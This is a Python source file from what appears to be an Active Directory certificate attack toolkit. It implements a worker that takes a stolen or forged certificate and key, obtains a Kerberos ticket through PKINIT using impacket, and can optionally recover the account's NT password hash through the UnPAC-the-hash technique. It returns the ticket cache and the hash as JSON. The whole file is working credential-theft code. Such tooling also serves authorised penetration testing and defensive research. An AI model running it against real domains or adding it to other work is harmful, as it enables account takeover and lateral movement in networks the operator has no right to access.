"""Isolated PKINIT worker: JSON payload on stdin, JSON result on stdout.

Runs the whole Kerberos exchange out of the main process, as the MS-ICPR and CA-policy workers
do. It obtains a TGT by PKINIT (RFC 4556) and, only when asked, recovers the account's NT hash by
UnPAC-the-hash: a user-to-user TGS-REQ to self whose PAC carries the PKINIT credential buffer.
"""

from __future__ import annotations

import datetime
import json
import secrets
import sys
from typing import Any

from impacket.krb5 import constants
from impacket.krb5.asn1 import AS_REP
from impacket.krb5.ccache import CCache
from impacket.krb5.crypto import Key, _enctype_table
from impacket.krb5.kerberosv5 import KerberosError, sendReceive
from impacket.krb5.types import KerberosTime, Principal
from pyasn1.codec.der import decoder, encoder

from ce2t.codecs import kerberos, pac, pkinit
from ce2t.models.constants import KERBEROS_NONCE_BITS


def obtain_credentials(payload: dict[str, Any]) -> dict[str, Any]:
    domain = payload["domain"].upper()
    kdc_host = payload["address"] or payload["dc_host"]
    client = Principal(payload["username"], type=constants.PrincipalNameType.NT_PRINCIPAL.value)
    certificate_der = bytes.fromhex(payload["certificate"])
    private_key = pkinit.load_private_key(bytes.fromhex(payload["key"]))
    kdc_certificate_der = bytes.fromhex(payload.get("kdc_certificate") or "")

    diffie_hellman = pkinit.DiffieHellman()
    nonce = secrets.randbits(KERBEROS_NONCE_BITS)
    as_req, body_der = kerberos.build_as_req(client, domain, nonce)
    now = datetime.datetime.now(datetime.UTC)
    padata = pkinit.build_pa_pk_as_req(
        certificate_der,
        private_key,
        body_der,
        nonce,
        KerberosTime.to_asn1(now),
        now.microsecond,
        diffie_hellman,
    )
    kerberos.set_pk_padata(as_req, padata)

    reply = sendReceive(encoder.encode(as_req), domain, kdc_host)
    as_rep = decoder.decode(reply, asn1Spec=AS_REP())[0]

    # Bind the reply to our fresh nonce; authenticate it against the KDC cert when one is pinned.
    server_public = pkinit.parse_pa_pk_as_rep(
        kerberos.pk_as_rep_value(as_rep),
        expected_nonce=nonce,
        kdc_certificate_der=kdc_certificate_der,
    )
    shared_secret = diffie_hellman.shared_secret(server_public)
    cipher = _enctype_table[int(as_rep["enc-part"]["etype"])]
    reply_key = Key(cipher.enctype, pkinit.octetstring2key(shared_secret, cipher.keysize))

    session_key = kerberos.session_key(as_rep, reply_key)
    ccache = CCache()
    ccache.fromTGT(reply, reply_key, reply_key)

    identity = Principal()
    identity.from_asn1(as_rep, "crealm", "cname")
    result: dict[str, Any] = {
        "authenticated": True,
        "identity": str(identity),
        "realm": str(as_rep["crealm"]),
        "ccache": ccache.getData().hex(),
        "nthash": None,
        "errors": [],
    }
    if payload.get("want_nthash"):
        # The TGT is already in hand. A failure here is the hash step's, not PKINIT's, so it is
        # reported against that step and the ticket is still returned.
        try:
            result["nthash"] = _unpac_nthash(
                reply, session_key, reply_key, str(as_rep["crealm"]), kdc_host
            )
        except KerberosError as exc:
            name = constants.ERROR_MESSAGES.get(exc.getErrorCode(), ("KDC error",))[0]
            result["errors"].append(f"UnPAC-the-hash failed: the KDC returned {name}")
        except ValueError as exc:
            # Raised by the credential codecs; these messages carry no key material.
            result["errors"].append(f"UnPAC-the-hash failed: {exc}")
        except Exception as exc:  # noqa: BLE001 - any other failure is reported redacted
            result["errors"].append(f"UnPAC-the-hash failed ({type(exc).__name__})")
    return result


def _unpac_nthash(
    tgt: bytes,
    session_key: Key,
    reply_key: Key,
    domain: str,
    kdc_host: str,
) -> str:
    request = kerberos.build_u2u_tgs(tgt, session_key, secrets.randbits(KERBEROS_NONCE_BITS))
    reply = sendReceive(request, domain, kdc_host)
    return pac.nthash_from_pac(kerberos.pac_from_tgs(reply, session_key), reply_key)


def main() -> int:
    try:
        payload = json.loads(sys.stdin.read())
        print(json.dumps(obtain_credentials(payload)))
        return 0
    except KerberosError as exc:
        # The symbolic error name is safe to surface; the message never carries key material.
        name = constants.ERROR_MESSAGES.get(exc.getErrorCode(), ("KDC error",))[0]
        print(json.dumps({"authenticated": False, "errors": [f"KDC rejected PKINIT: {name}"]}))
        # Only the AS exchange reaches here; the hash step reports itself above.
        return 0
    except Exception as exc:  # noqa: BLE001 - any failure is reported as a redacted reason
        reason = f"PKINIT failed ({type(exc).__name__})"
        print(json.dumps({"authenticated": False, "errors": [reason]}))
        return 0


if __name__ == "__main__":
    raise SystemExit(main())
